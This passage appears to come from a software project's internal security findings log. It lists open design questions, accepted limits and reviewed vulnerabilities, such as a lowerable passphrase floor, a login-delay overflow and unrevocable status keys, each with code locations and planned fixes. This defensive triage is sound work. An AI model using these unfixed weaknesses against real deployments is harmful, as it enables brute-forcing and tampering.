- The account recovery code is replaced at every passphrase change (now). Ask for a code after login when an account has none?
- Sessions of at most a week, renaming the Stone Administrator's account, the German "Stein-Administrator".

**Limits and defaults**
- Trusted proxies. Now: none (every client behind a proxy is one source, with one share of the passphrase places, one login delay per name and one share of the body places: HTTP4-2). Build a precise mechanism (a socket file only the proxy may open, or a secret header), or keep `local` as the scripts' default?
- `*` in `eds.cors.value`. Now: refused (origins only). Confirm.
- The login delay never refuses (00b80d9b): it applies to the answers of failed attempts only, after the passphrase is checked. A brute-force lock per source (parked) gives many sources more guesses, and neighbours behind one NAT lock together. Parallel guessers are not slowed by the delay (`AVAIL-2R`, accepted for 2.0).
- Stream pace floor 32 KiB/s and the body limits (now constants: 10 s grace, 32 body places per source, one heap budget; parked: size classes with 64 KiB and 60 s for large bodies). Settings or constants? A JSON body over 64 KiB must arrive within about 70 s (16 MiB inline needs about 2.2 Mbit/s). The default for slow links, and a hint of the setting in the 408 text (R5-HTTP-9): recommendation: the hint now, the number with the limits topic. **Decided (Q14, 2026-12-06): the floor stays 32 KiB/s; only the hint in the 408 text is to come (R5-HTTP-9).**
- Fair shares of stream places are best effort, many accounts and addresses still win (HTTP4-4); the header read deadline is not possible with the current Vert.x (BLACKBOX4-9; the proxy templates mitigate). **Decided (Q15, 2026-12-06): both are accepted as documented limits for 2.0.**
- Feature entries: parked limits of 2000 entries a day, 500 events a day, 60 track points an hour per Member. Now: none. Defaults right?
- Download tokens. Now: bound to the live Session. Enough, or a key per token (schema change)?
- Delete of a Circle while writes are in flight. Now: answered busy after the lock timeout (3 s), "try again"; it is no longer a deadlock with a copy. Mark the Circle as being deleted instead?
- Tolk and the name rule (NAMES-CHAMBER-1). Now: Tolk checks the dot rule only, also in chambers; Rune and the stone share the vector file `name-vectors.txt`. Take over the whole rule in Tolk, or leave it?
- READ Members can't remove their own entries of a WRITE kind (author rule, now). Allow removal but not change?
- Calendar: parked, the kind decides who an event is about; now Rune reads the "For" list (AUTHZ4-2). Should a call event need `activity`?
- CSP `connect-src https:` of Rune (WEB-4) and HSTS includeSubDomains/preload.
- FitNesse: the parked guard needs javac and jar at its start; the replace, symlink, publish, importAndView and instruction responders are removed there. `TOLK_ALLOW_HTTP` naming.
- Tolk and a plain-http stone not on the loopback: passphrase and frames go through the environment's proxy (T2-1). Answered 2026-12-07: name the proxy in the warning and document NO_PROXY; the transport is not changed (reduced, not fixed).

**Accepted residues to confirm**
- Rows moved under a non-folder before 96ff101f stay hidden and keep their target undeletable; no repair (TOPIC1-4; 2.0 not live). Revisit if such a database must be kept.
- A Session whose lookup checksum was made with the old MasterKey but whose crypto was sealed with the new one is left to expire (T3-1; written as decided in `PLAN.md` by the topic-3 fix, not by the owner).
- One row which fails its seal holds off the MasterKey take-over until it is repaired (R2-DATA-8; the round-3 reviewers called it as designed).
- A database writer can put an older valid row back (a removed Member's, a lower trust level), delete rows and restore an older database (R5-CRYPTO-1). SECURITY.md lists it as a limit. Recommendation: accept, and write it down fully; a freshness counter would be a schema change before go-live.

**Added by round 8**
- Feature rules (R8-FEAT-5). A kind with `keep: member` is replaced by its author whatever `change` and `remove` say. Which rule wins? (R8-FEAT-8, entries of a kind a replaced declaration dropped, is Accepted as a written limit in cce255e5; an option only: let the author or the Administrators remove such an entry, about 10 lines, no model change.)
- Pending invitations (AUTH-6, round 8). Now: a pending invitation outlives the demotion or removal of its issuer (a removal only until the rotation completes), and a Circle Administrator can't list or revoke pending invitations. Reopen? A schema change (the inviter on the grant) is decided before go-live; dropping every pending grant of the Circle on a removal or demotion needs none.

**Design work waiting** (from the backlog, each its own topic)
- The body-slot design (HTTP4-1, HTTP4-2): the parked F1 variant is reviewed; proposed instead (2026-12-02): the simpler topic "Simple source-independent limits on slow bodies and downloads" (Summary).
- Early detection of a next MasterKey source which differs from the database's (TOPIC6-6) and the owner of `masterkey.next` in `stone check` (NEW-10).
- Values written behind the take-over by request paths (NEW-6, NEW-7).
- The skeleton migration of existing stones (parked: an operator restart with `EDS_RESEAL_ON_START`; automatic?).
- Old rows under a non-folder in the sanity check; `eds_status_keys.label`, `eds_attempts` and `invited_by` unsealed.
- The invitation answer could carry its expiry time (RUNE4-8); a per-room entry quota for Rune; a start warning of `SourceFilter` for wide ranges.
- Operations: Go toolchain advisories (R2-OPS-8), a CI check for unused CVE suppressions, the untested Caddy template, release automation, CodeQL/Semgrep/OSV.
- Rune's administration page lacks the new settings (invitation limits, entries per Member).
- Old test-only suppressions (`findsecbugs:PATH_TRAVERSAL_IN` in ManagementBeanMasterKeyTest) to rework.
- Mixed-version stone pairs (new seals and feature declarations against old stones) before go-live.

## Parked work

Kept as it was written. The branch `iteration/round-2` is not in the checkout this file was written on (2026-12-10: `feature/refactor` and `master` only), so nothing below was read again.

`iteration/round-2` (head 905537bb; the streams end at 1b97d719, its own commits since 572d3580: `git log feature/refactor..iteration/round-2`) holds the fixes of round 4 by four streams, each reviewed by a reviewer who did not write it and corrected after the review. Verification of the combined tree (2026-12-02): **red**. FitNesseSuiteIT 1 wrong of 932 (EDS.API), TwoStonesIT fails at "the connection authenticates", SonarQube 39 new violations (new coverage 95.9 %); eds-core 2081 tests and the PostgreSQL tests green. So nothing of it is merged; it is to be taken over topic by topic (cherry-pick per topic, then the topic's own review and verification).

| Stream | Main commits | Review fixes | Round-4 findings it addresses |
|---|---|---|---|
| F1: HTTP bodies, stream places, TLS, contract answers | 78d4315d, 18362feb, afe48f34, b9699f1f (merge 04e89f95) | fa65b8d9 | HTTP4-1 to HTTP4-8, OPS4-2, DATA4-5, BLACKBOX4-1, BLACKBOX4-4, BLACKBOX4-5, BLACKBOX4-9 (proxy part), BLACKBOX4-10, BLACKBOX4-12 |
| F2: names, estimator, skeleton | 14d3e6b6, ed39641d, 2fb76ffa, a482c823, c4a0a635, 22649cb9, ba33ad4a (merge 097fbda5) | e6ea413c, d6e6f09e | AUTHZ4-3 to AUTHZ4-7, AUTHZ4-10, BLACKBOX4-2, BLACKBOX4-6, BLACKBOX4-7, OPS4-6, OPS4-7, RUNE4-5 |
| F3: locks, attempts, seals, calendar, invitation limits | 58710626, 1c3e4c85, 8d034fb8, 42796025, 61d72185, 057bde81, 57d7c494, cf472813 (merge 1b97d719) | 03e009c1, 217864b7 | AUTHZ4-1, AUTHZ4-2, CRYPTO4-1, DATA4-1 to DATA4-4, DATA4-6, BLACKBOX4-3, BLACKBOX4-8, RUNE4-1 (event cap), RUNE4-7 (per-Member cap) |
| F4: Rune, Tolk, operations, documents | 33abc91d, 642dd87c, d0b7ecbd, 1aa1271b, 547a3dba, d9235b94, 770ae229 | 1eb1433e, 6b0dc415, b211b314, 217ce0ee, 88b1093b, 5c81a19e, 988b01bf | AUTHZ4-8, AUTHZ4-9, RUNE4-1, RUNE4-2 (notice only), RUNE4-3, RUNE4-4, RUNE4-6, RUNE4-8, OPS4-1, OPS4-3 (fingerprint), OPS4-4, OPS4-5, OPS4-8 to OPS4-11, CRYPTO4-2, CRYPTO4-3, BLACKBOX4-11 |

The estimator part of F2 (14d3e6b6, e6ea413c: AUTHZ4-5, BLACKBOX4-2, BLACKBOX3-5, OPS4-6, AUTHZ4-6, CLI-5, and the estimate of AUTHZ4-10) was applied to `feature/refactor` by hand in Wave 2 with the machine rule for a binary MasterKey source of 4ef8a923, e64cdaa5, cce255e5 kept; its Tolk side with it; those rows left the file. DATA4-4, OPS4-1, OPS4-2/HTTP4-3 (in part) and OPS4-3 (in part) were since closed in `feature/refactor` by topics 1, 2, 5 and 6, on their own simpler fixes; their parked commits are superseded. BLACKBOX4-4 (18362feb) and the start messages of BLACKBOX4-12 (afe48f34) were taken from it into `feature/refactor` as `5061745d` and `9d6f051d` (2026-12-03).

The stream reviews found 29 findings in the parked code (F1-1 to F1-5, F2-1 to F2-9, F3-1 to F3-8, F4-1 to F4-7). 28 were fixed by the review-fix commits above, **none of which was reviewed again**; F2-6 is open there (existing rows keep their old `name_lower`, so a name with a mapped look-alike can't log in until the stone is restarted with `EDS_RESEAL_ON_START`; no automatic migration). Ten of them describe a flaw which exists in `feature/refactor` (some in a worse form) and are carried by a row here: F1-1 (HTTP4-1), F2-5 (BLACKBOX4-6, BLACKBOX4-7), F3-1 (AUTH-7, fixed), F3-2 (AUTH-2), F4-1 (RUNE4-1), F4-2 (own row), F4-3 (own row; related RUNE4-6), F4-4 (own row), F4-5 (AUTHZ4-8), and the empty passphrase file of F4-7 (AUTHZ4-9). F4-2 to F4-4 were triaged on 2026-12-03 from the F4 review of 770ae229; F4-6 and the rest of F4-7 concern code which exists only on `iteration/round-2` (the proxy check of `stone check`, Tolk's `--passing` notice and the Windows owner check), and F4-1 and F4-5 are the parked fixes' own gaps in rows which already exist. The others came with the streams' own code. d6e6f09e reports one failure of PostgresPeersListenTest which passed when run alone (a flaky test, not analysed).

## Known limits

Documented limits, not defects; each is written in the document named, and the row named carries what is still open about it.

- **Many sources share out the places.** The passphrase places, the login delay and the pre-AUTH sockets are shared by source: a botnet or an IPv6 range of many /64 still takes every place, and everybody behind one NAT or behind an untrusted proxy is one source. `SECURITY.md`, "The cost of a passphrase, and unknown names" (AVAIL-2R, AVAIL-3).
- **Fair shares of the stream places are best effort.** Shares by source first, then by Member; many sources each holding a place keep everyone else's streams out. Accepted (Q15, 2026-12-06). `SECURITY.md`, "Places of the streams"; `RUNNING.md` (stream limits and "The limits which stay") name it (HTTP4-4).
- **No header read deadline.** The HTTP layer of Vert.x has none, and there is no limit of the connections open at once; a client which trickles its headers keeps a connection until the idle timeout. `SECURITY.md`, "Safe defaults of the server", "Slow and idle connections"; the proxy in front absorbs it (BLACKBOX4-9, AVAIL-4).
- **DNS rebinding of a MasterKey source.** The name checked for a public address is resolved again at the connection. `SECURITY.md`, "The MasterKey source". Re-found in round 6 (R6-CRYPTO-7): the reviewer wants the connection to use the address which was checked.
- **Look-alikes which the table does not hold** (small capitals, two-letter pairs such as `rn` and `m`, accents, thousands of other Unicode pairs) are different names; names which differ only in `i`, `l`, `1`, `|`, `o`, `0` clash by design. `SECURITY.md`, "Names, invitations and Circle Administrators" (Wave 2 increment 12, names).
- **The clipboard.** Rune empties a copied recovery code when the dialog closes and after a minute, but a clipboard history or manager may keep it, and a page without the focus can't write the clipboard (the browser refuses), so a tab in the background is emptied only when it gets the focus again. `RUNE.md`, the account recovery code; the focus case is written only in `secret-clipboard.ts` (RUNE3-5, AUTHZ4-8).
- **Peers channel.** The CPU of reading the notifications of a flood is the database's and the stone's. `SECURITY.md`, "Several stones on one database".
- **Two changes of one account at the same moment** answer the second with 401 "Cannot authenticate" though its passphrase was right when checked; a retry with the passphrase now in force works. Accepted (owner, 2026-12-07). `SECURITY.md`, "Accepted limits, gathered" (R8-DATA-4).
- **Claims held by a database session** stop the rotations and the sanity job until the owner ends that session; the stone only counts and tells. `SECURITY.md`, "Several stones on one database" (PEER-2).
- **An old MasterKey source kept as the main one** after a replacement, on a database whose holder marked the new version as next again, is used. `SECURITY.md`, "Replacing the MasterKey"; `RUNNING.md` says to remove the old source.
- **Rows put back, rows deleted, an older database restored.** A database writer can replay an older valid row with its seal, delete rows and restore an older database; the seals bind a row to its id, not to its age. `SECURITY.md`, "What a database writer can still do" (R5-CRYPTO-1, which holds the owner question of a freshness counter).
- **The Tolk agent** serves any process of the same user, as `ssh-agent` does. `TOLK.md` (CLI-6).
- **What the database shows without the MasterKey** (names of chambers aside, sizes). `SECURITY.md`, "What the stone still sees" (CRYPTO-8).
- **Display names are not unique** (owner decision: not unique, never empty, plain text). `SECURITY.md`, "Names, invitations and Circle Administrators": every client shows the account name beside the display name (INPUT-8).
- **What is set or installed after a commit.** A setting is applied to this stone, and a MasterKey installed by a first setup is kept, only when the transaction has committed (an undo of the install after a rollback). What is left, the first four in `SECURITY.md` (Settings): a commit of unknown outcome (Narayana `UNKNOWN`; heuristic outcomes count as committed) leaves this stone's settings stale until the next reload and locks a key of a first setup; two stones can apply two changes of one setting in the other order (it needs a stall of the committing thread longer than a peer round trip, and only the Stone Administrator changes settings); a repeat request of the same administrator for the old value in the microseconds between the commit and the apply is judged unchanged; a first claim which races a rolled-back one can end locked with a success answer (one MasterKey request puts it right); a commit failure after the undo in `loadMasterKey` surfaces as an exception of the start, with the key locked.
- **A rotation can be put off by a long write.** The end of a rotation of a Circle Secret does not wait for a write which still holds the retiring secret: it answers "more", waits 5 s and tries again (four gaps in a round), then the hour tries it later (at the next request of a Trustee; a restart forgets the wait); a write in flight at the start delays the end by at most its own length (up to the transaction timeout of 3600 s), no other write waits for the end. A Circle stuck on an earlier FAILED object sleeps about 20 s per hourly attempt. `PLAN.md` (the end of a rotation), `RUNNING.md`.
- **Logins of one account at the same moment may leave a few sessions more than the limit** (k such logins: up to k-1 more) until the next login brings it back. `PLAN.md` (Sessions), `SECURITY.md`, `RUNNING.md`.

## Details

The rows of 2026-12-10 and 2026-12-13 in full, then the rows carried over which are open or partly fixed. An accepted row has its line in the Overview only; how it is reproduced and what would close it is in the file as it was (`git show 374ac663:accessories/design/FINDINGS.md`).

### The rows of 2026-12-10 and 2026-12-13

#### R10-AUTH-1: The passphrase floor can be lowered: the new value of `eds.passphrase.min.length` or `eds.passphrase.min.entropy.bits` is never checked against the current one

- Severity: Medium; traced by the reviewer
- Scope: The stone; relevance: Fix if cheap
- Where: SettingManager.java :335-340 (checkAllowedValues), :226, :258-270 (checkStandardSetting); SECURITY.md :100, :108
- What: Reported by REVIEW_MISTRAL.md (2026-12-13, a fresh review of the whole code base at c6266d99, seven area reviewers, each with a fresh context) (AUTH1): the settings check accepts any value of the static range, so a floor raised to 40 and 90 can be set back to 20 and 70, against the documents ("never lower them"; "the floor is checked by the settings request"). A lower floor counts for each passphrase chosen afterwards.
- Reproduction: The reviewer ran it (40/90 accepted back down to 20/70). Read by us, not run.
- Status (2026-12-13): reported by the Mistral review (AUTH1, Medium, run by the reviewer: 40/90 accepted back down to 20/70), confirmed by us in the code (read): `SettingManager.checkAllowedValues` :335-340 checks the two floors only against the static ranges 15..128 and 64..128, and `checkStandardSetting` is static and gets no current value, though the caller (:226) has it. Not run by us. Rating: the reviewer's Medium stands on SECURITY.md :100 ("Each administrator may raise either, never lower them"); we note that only the Stone Administrator can change a setting (`requireStoneAdministrator`, SettingManager :112), so this is a rule which does not hold for the one who may set it, and for a stolen Session of it, not an escalation by anybody else.
- To close it: Refuse a floor value below the current one in `checkStandardSetting` (one change for both settings), with the current value passed in; a test which raises and then lowers. If the owner wants the floor to be lowerable, SECURITY.md and the setting description say so instead.

#### R10-HTTP-3: A status key with a path-hostile label (`/`, `%`, ...) can be made but not withdrawn: DELETE /status/keys/{label} gets the label percent-encoded and does not find it

- Severity: Medium; traced by the reviewer
- Scope: The stone; relevance: Fix if cheap
- Where: StatusService.java :165-173 (the @PathParam), StatusManager.java :168-228 (createKey, deleteKey, labelOf), NameRule LABEL, PlainPath.java :41; EdsPlainPathTest :222-228
- What: Reported by REVIEW_MISTRAL.md (2026-12-13, a fresh review of the whole code base at c6266d99, seven area reviewers, each with a fresh context) (HTTP1): the key is created, the DELETE with `probe%2Fslash` answers 404 and the key reads the status until a database writer removes it: a credential which does not expire (R9-AUTHZ-2 is the neighbour) with no way to revoke.
- Reproduction: The reviewer ran it live. Not run by us.
- Status (2026-12-13): reported by the Mistral review (HTTP1, Medium, run on a live stone: 404 on `probe%2Fslash`), partly confirmed by us in the code. Confirmed: the label of a status key is held only to the rule LABEL (`NameRule`, which does not refuse `/` or `%`), `PlainPath` lets `%HH` through in that one segment ("the one segment which is the label of a status key"), and the one test which sends a DELETE for such labels (`EdsPlainPathTest` :222-228) only asserts that the answer is not the refusal text; it creates no such key, so nothing proves that a key which exists can be withdrawn. Not confirmed by us: the live 404 (not run; the machine is busy). The reviewer's Medium rests on withdrawal being the only revocation.
- To close it: Percent-decode the path parameter (or address the key by id), or restrict the labels of status keys to path-safe characters (the one-line way); a test which makes a key with such a label and withdraws it.

#### R10-DATA-2: A reader which straddles the end of a Circle Secret rotation gets a Trustee row without its previous key, fails the row seal and raises a false tamper alarm on a healthy database

- Severity: Medium; traced by the reviewer
- Scope: The stone; relevance: Own ticket, in progress (B plus C: 7 to 8 h)
- Where: TrusteeEntity.java :159-161 (previousKey EAGER, not optional = false), :254-261 (sealFields), :287-290; RotationManager.java :398-432 (end); RotationDao.java :219-223; tickets/round10/R10-DATA-2.md
- What: When a Member leaves a Circle (and periodically) the Circle Secret is rotated; about five seconds after the last object is moved the rotation ends and deletes the retiring key row in the transaction which also sets `previous_key` to null on every Trustee. A request which reads Trustee rows across that commit loads `previousKey = null`, fails the seal, logs `row seal mismatch table=eds_trustees` and answers INTEGRITY_ERROR on an intact database; a retry works. An alarm which fires on a healthy database teaches the operator to ignore the true one. Medium by the reviewers and by the ticket.
- Reproduction: Not reproduced by a run (the T1 harness is part of the ticket). The flake of `flow.ts` is the same alarm seen in a run.
- Status (2026-12-13): our own finding (the ticket `tickets/round10/R10-DATA-2.md`, L0/L1/L2 and R2 review applied), now corroborated by the Mistral review (DATA2, Medium, reasoned line by line, independently by two reviewers; the crypto reviewer verified every code claim of the ticket and that the planned fix keeps `previous_key_id` sealed). The interleaving has not been reproduced by a run (the T1 harness did not exist at c6266d99). IN PROGRESS: implemented in a branch and in correction rounds, NOT merged; this row is not closed. This is also the cause of the flake of the flow step `flow.ts` "stored record failed its integrity check".
- To close it: The ticket: option B plus C (7 to 8 hours, one 15 minute load test); the owner sets the budget. Not merged.

#### R10-DATA-3: An upload (or any other write of content) and a write of an entry by the same Member in the same Circle can deadlock on H2: the stored-bytes row and the Trustee row are taken in opposite orders; the upload is rolled back and answered 503

- Severity: Medium; traced by the reviewer
- Scope: The stone; relevance: Own ticket, in progress (option B, reorder: 9.5 h)
- Where: UploadDataManager.store :163-250 (no Circle lock), DataDao.writeContent :259-269, CommonDao.changeStoredBytes :755-760, :778-788, ProcessDataManager :238, FeatureDao :383; tickets/round10/R10-DATA-3.md
- What: The upload takes the stored-bytes row and then the Trustee hold; a Feature writer takes the Trustee hold and then the stored bytes. On H2 the Trustee hold is exclusive, so the two deadlock and one of them loses (the upload, with a 503 and no retry in Rune); on PostgreSQL the hold is `FOR SHARE` and shared holds do not conflict. H2 is the test stone, the trial stone and the database of the flow gate. No data is damaged and nothing leaks.
- Reproduction: The reviewer and the investigator of the ticket ran it on H2 (10 of 45 stress runs at far higher contention than real use for the investigator).
- Status (2026-12-13): our own finding (the ticket `tickets/round10/R10-DATA-3.md`, R2 review applied), now corroborated by the Mistral review (DATA1, Medium, confirmed by a proof of concept: on the real schema under H2 a data writer and a Feature writer deadlock with SQLState 40001, the upload is rolled back and answered 503, and Rune has no retry for `PUT /data/{}/content`; the planned order ran free of deadlocks; H2 2.4.240 has no `FOR SHARE`, so on PostgreSQL it stays Low). IN PROGRESS: implemented and in correction rounds, NOT merged; this row is not closed. The H2 deadlock is the cause of the flakes seen in H2 runs of the flow step.
- To close it: The ticket: option B (every writer takes the Trustee row before the stored bytes), 9.5 hours (8 to 12), one 15 minute load test; the owner sets the budget. Not merged.

#### R9-AUTHZ-2: Status keys are made and withdrawn by any account with the role ADMIN, with a Session; the documents say the Stone Administrator

- Severity: Low; read in the code again by the coordinator
- Scope: The stone; relevance: Owner decision
- Where: StatusManager.administrator :120-124 (`getMemberRole() != ADMIN`), createKey :160, deleteKey :169; STATUS.md; SECURITY.md (changes of the stone are checked against the sealed mark)
- What: An administrator by role who is not the Stone Administrator, or a stolen Session of one, makes a status key: a credential which does not expire, belongs to nobody and keeps reading the status after that account is demoted or deleted; the same account withdraws the keys of the Stone Administrator. **2026-12-13 (REVIEW_CODEX.md, item 4, release judgment: Medium; not checked beyond reading):** the review asks that one authorization matrix be published (host administrator, Stone Administrator, an additional ADMIN, Circle ADMIN; the credential needed for each action; which decisions are rechecked after a lock wait), that it drive both the documents and parameterized tests for passphrase and Session credentials, and that this question be resolved before the matrix counts as complete. Mistral AUTH3 (R10-AUTH-3) found `StatusManager.administrator` :120-124 to be one of three texts which say Stone Administrator where the code means any role ADMIN. The owner decision is still open.
- Reproduction: Not run.
- To close it: `requireStoneAdministrator()` in createKey and deleteKey (the read stays with the role), or write the exception into STATUS.md and SECURITY.md.

#### R9-AUTHZ-3: The login delay overflows and switches itself off when `eds.auth.delay.base.millis` is 8590 or more

- Severity: Low; read in the code again by the coordinator
- Scope: The stone; relevance: Fix if cheap
- Where: LoginDelay.java :95-96 (`MAX_DOUBLINGS = 30`, "2^30 times the longest base is still a long"), :214-217; Settings.MAX_AUTH_DELAY_MILLIS = 60000
- What: `toNanos(baseMillis) << min(doublings, 30)` is larger than a long from a base of 8590 ms (the setting allows up to 60000). The negative result goes through `Math.min(capNanos, ...)` and puts the next free moment in the past: after the free attempts and about 30 counted wrong passphrases of one name and source, every further wrong answer comes without a delay (with a base of 60000 from the 28th doubling).
- Reproduction: Arithmetic only: 8589 ms stays positive at 30 doublings, 8590 does not.
- To close it: Clamp before the shift (the cap when `doublings >= Long.numberOfLeadingZeros(baseNanos) - 1`); a test at the largest base.

#### R9-AUTHZ-4: An invalidated account can be made a Trustee again, which defeats the rule of the last Trustee

- Severity: Low; traced by the reviewer
- Scope: The stone; relevance: Accept (proposal)
- Where: ProcessMemberManager.invalidate :998-1030, addToCircle :505-524; ProcessTrusteeManager.addTrustee :117-119
- What: `invalidate()` takes the account out of its Circles so that it never counts as "another Trustee", but nothing marks the account. A Circle Administrator adds it as ADMIN and leaves: the Circle is left with one Trustee whose keys nobody holds; its data is unreadable and counts against the ceiling until the Stone Administrator deletes the Circle.
- Reproduction: Not run.
- To close it: A sealed mark set by `invalidate()` and refused wherever a pending invitation is refused (a schema change: decide before go-live).

#### R9-AUTHZ-5: Two inviters who replace the same expired invitation at the same moment leave one which cannot be accepted

- Severity: Low; plausible: the logic was traced, the effect not shown
- Scope: The stone; relevance: Accept (proposal)
- Where: ProcessMemberManager.inviteLocked :299-302, :419-447; acceptance :1275-1292
- What: The expired row is read and written again without a lock and inviters of different Circles share none: the second token wins, the row carries the grants of both Circles, and the acceptance fails on the first grant until the expiry or a rotation. **2026-12-13 (REVIEW_MISTRAL.md, AUTH2, R10-AUTH-2):** the same path, `inviteLocked` for an expired invitation, with a worse outcome than two inviters: the stale `saveChecked` of an inviter overwrites an account which was just accepted back into a pending invitation (keys, passphrase, salt and recovery code destroyed, Trustee rows unreadable). Reported with the reading, not confirmed by us (we have not run it); see R10-AUTH-2, which may change the relevance of this row.
- Reproduction: Not run; a narrow window.
- To close it: `lockMemberIfThere` on the expired row and a read anew before it is replaced, or skip and delete a grant which does not open at the acceptance.

#### R9-CRYPTO-2: A rotation of a Circle Secret which ends with an exception is offered again at every request of a Trustee, with no wait

- Severity: Low; read in the code again by the coordinator
- Scope: The stone; relevance: Fix if cheap
- Where: RotationBean.rotate :133-149 (catch RuntimeException, ERROR with the stack, `finished`); `CircleRotations.retryLater` is called for the outcome MORE only (:166)
- What: A lasting failure in `RotationManager.start` (a Trustee row which fails its seal, a damaged `external_key` or `circle_key`, neither of which a seal covers) makes every request of the Circle claim the advisory lock (up to 20 s on the request thread), start a job, lock the Circle row and write an ERROR with a stack trace; the rotation never starts and the old secret stays in use. A database writer causes it with one UPDATE. Visible only as the flood of ERROR lines (the held claim of PEER-2 is at least counted). Extends REV-N3.
- Reproduction: Not run.
- Partly covered (R9-CRYPTO-1, 2026-12-11): a RecordIntegrityException in `rotate` now logs one line without the stack and calls `retryLater` for one hour, and `endStep` and `removeLeft` rethrow it. Any other RuntimeException is still offered again at every request.
- To close it: `retryLater` (or a shorter wait) in the RuntimeException branch, and the Circle in the status as an overdue claim is.

#### R9-CRYPTO-3: The start sets up a first MasterKey on a database which is not empty, and commits it

- Severity: Low; read in the code again by the coordinator
- Scope: The stone; relevance: Fix if cheap
- Where: MasterKeyManager.loadAtStartup :158-165 (`stored == null` -> `setupMasterKey`), :853-870; ManagementBean.loadMasterKey :316-342
- What: When the `eds_masterkey` rows are gone (a partial restore, a database writer) and the stone starts with its usual source, it makes a new version 1 with a new salt and writes the seal manifest anew, without looking whether the stone has accounts or Circles (the request path refuses that, `claimStone`). The settings then fail their seals and the stone stays locked, but nothing rolls back: the new row and manifest are committed, the old row can no longer simply be put back, and the operator is pushed to `EDS_RESEAL_ON_START`, which blesses every row as it stands.
- Reproduction: Not run.
- To close it: In `loadAtStartup`, with no MasterKey row and `countMembers() != 0` or `countCircles() != 0`: stay locked with an ERROR and change nothing; mark the transaction for rollback whenever the start ends locked.

#### R9-CRYPTO-4: In a MasterKey replacement the wait before rows are sealed with the new version (30 s) is shorter than the watch of the other stones (60 s): a stone which missed the message raises false integrity alarms

- Severity: Low; read in the code again by the coordinator
- Scope: The stone; relevance: Fix if cheap
- Where: MasterKeyRotationBean.java :50 (`GRACE_MILLIS = MasterKey.DEFAULT_NEWER_DELAY_MILLIS`, 30000), :56 (`RETIRE_GRACE_MILLIS` 90000); MasterKeyRotationRunner.java :79 (`every = "1m"`); RowSeal.verify, MasterKey.lacksNewer
- What: A stone which did not get the peers message loads the new version at its next minute tick only. Until then (up to about 30 s) every row the job has sealed anew fails on it: INTEGRITY_ERROR or a wrong passphrase, the row alarm, the counter. It heals at the tick; it is a false tamper alarm in the one procedure in which the operator is told to watch for them. **2026-12-13 (REVIEW_CODEX.md, item 2, release judgment: High; the review did not reproduce it):** asks that the retirement of the old MasterKey version waits for evidence of completion (a durable version check coordinated with the committing writers, on every stone), not for a longer fixed wait, and an acceptance run on disposable PostgreSQL data with two stones (commits across the replacement, rollback, peer restart, interrupted migration; after a clean restart the set of acknowledged object ids and digests is compared). We have not run it. The owner decides how much of this the 2.0 release needs.
- Reproduction: Not run; needs a lost or late notification.
- To close it: A first wait longer than the watch (90 s, as the retire wait), or let the job see that the other stones have the version.

#### R9-CRYPTO-5: A long transaction can write back values sealed with a MasterKey version which was retired meanwhile

- Severity: Low; plausible: the logic was traced, the effect not shown
- Scope: The stone; relevance: Accept (proposal)
- Where: MasterKeyRotationManager.rewrapUnchecked :297-325, retire :430-447; MemberEntity, TrusteeEntity, InvitationEntity (no `@Version`, no `@DynamicUpdate`)
- What: A request which loaded an entity before the job reached it and flushes it after `retire` writes all columns of its stale copy, the old-version salt, private key or Circle Secret among them, under a new row seal; they can then never be opened. It needs a transaction which lasts over the retire (90 s and more) and dirties a Member or Trustee row late; no such request was found. The same family as NEW-7. **2026-12-13 (REVIEW_CODEX.md, item 2, with NEW-7 and R9-CRYPTO-4; release judgment: High, independent reproduction outstanding):** the review raises the priority for a storage product because a successful write carries a durability promise: once the old version is retired every acknowledged write must stay readable after a cold restart. The rotation tests it cites (MasterKeyRotationStartCommitTest :106-178) check the start of a transition, not the end. Reported, not verified by us; the owner decides whether the accepted limit of NEW-7 stays.
- Reproduction: Not run.
- To close it: `@DynamicUpdate` or a version column on the entities which hold MasterKey-sealed values, or let `retire` take the row locks first.

#### R9-CRYPTO-7: A MasterKey request can unlock a stone on an older version although the newest row is marked retired; the start refuses that

- Severity: Low; traced by the reviewer
- Scope: The stone; relevance: Accept (proposal)
- Where: MasterKeyManager.java :196-202 (the start), :693-713 (the request); SECURITY.md :451, :453
- What: "A stone which starts while the newest row is marked retired stays locked" holds for the start only. It needs the credential of the Stone Administrator and a database writer.
- Reproduction: Not run.
- To close it: The same check on the request path, or the sentence in SECURITY.md.

#### R9-FEAT-1: The storage ceiling counts the parts of content only: any account fills the database around it with Circles, empty Data Objects and Trustee secrets

- Severity: Low; traced by the reviewer
- Scope: The stone; relevance: Owner decision
- Where: StorageCeiling.java; CommonDao.java :753-836 (`eds_data_parts` only); ProcessCircleManager.createCircle :118-203 (every Member, no count); ProcessTrusteeManager :198-263; ProcessDataManager :136-162
- What: A standard account which repeats `createCircle` with a 32 KiB `circleKey` and a 64 KiB secret stores about 100 KiB a request outside `eds.data.max.total.size`; a WRITE Member does the same with empty Data Objects and folders, a Trustee with their own secret. Only the write places slow it; the ceiling reports room while the disk fills (see R6-BBOX-11, R8-FEAT-12). Not among the accepted limits of SECURITY.md.
- Reproduction: Not run.
- To close it: A limit of Circles per Member and per stone and of Data Objects per Circle, or count the sealed `circleKey` and secret bytes against the ceiling.

#### R9-FEAT-2: The protection of a feature folder hangs on the unsealed `name` of its row

- Severity: Low; traced by the reviewer
- Scope: The stone; relevance: Accept (proposal)
- Where: FeatureFolder.isFeatureFolder :61-67, isSwitchedOff :95; MetadataEntity.sealFields (the name is not in it); `circle_feature_folder_fk ON DELETE CASCADE`
- What: Both tests ask `name.startsWith(".")` before they look at the sealed `eds_circle_features.folder_id`. A database writer renames the folder (the seal holds): a WRITE Member then adds, moves and renames Data Objects in it, deletes it when empty (the cascade removes the feature of the Circle, an act of an administrator), and the folder of a feature which is OFF can be listed. Extends REV4-1, which accepts unsealed names as "a Member sees the wrong name" only.
- Reproduction: Not run.
- To close it: Decide by `findCircleFeatureByFolder` for every folder under the root, or seal the name of a feature folder.

#### R9-FEAT-3: `keep: age` does not count on the read paths of the Data API: an expired entry stays readable there (the part of R5-FEAT-3 which was not closed)

- Severity: Low; read in the code again by the coordinator
- Scope: The stone; relevance: Fix if cheap
- Where: FetchDataManager.java :148, DownloadDataManager.java :155, MediaManager.downloadToken :109 (each asks `FeatureFolder.isSwitchedOff` only)
- What: The feature API hides an entry past its age (`FeatureManager.expiry`, `FeatureDao.notExpired`), and FEATURES.md says it is shown "in no state of the feature". A READ Trustee who lists the root with `includeHidden` and the `.location` folder reads `track` entries older than the declared 24 hours through `/data`; they are deleted at the next add or listing of a feature which is ON, and never while it is READONLY. The row R5-FEAT-3 left the file on 2026-12-07 with this part open.
- Reproduction: Not run.
- To close it: In `FeatureFolder`, an entry past the age of its kind is "not found", as a switched-off feature is.

